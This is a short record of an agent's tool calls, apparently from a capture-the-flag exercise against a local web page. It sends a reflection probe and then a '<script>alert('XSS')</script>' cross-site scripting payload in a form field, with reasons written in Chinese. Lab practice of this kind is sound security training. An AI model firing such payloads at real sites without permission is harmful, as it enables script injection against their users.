# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"响应中 AAA 附近若保留原始尖括号则为未转义","identifier":"probe_escape_context","params":{"form":{"solution":"\"\u003e\u003cb\u003eAAA\u003c/b\u003e'"},"method":"POST","timeout":25,"url":"http://127.0.0.1:32918/page"},"reason":"探测反射上下文与转义规则（引号/尖括号是否被编码）","tool_name":"do_http_request"},{"expectations":"若执行成功返回 flag 或成功提示","identifier":"payload_script_alert","params":{"form":{"solution":"\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"method":"POST","timeout":25,"url":"http://127.0.0.1:32918/page"},"reason":"提交最直接的 script 标签 payload，观察判定反馈","tool_name":"do_http_request"}],"identifier":"probe_reflection_context"}
```

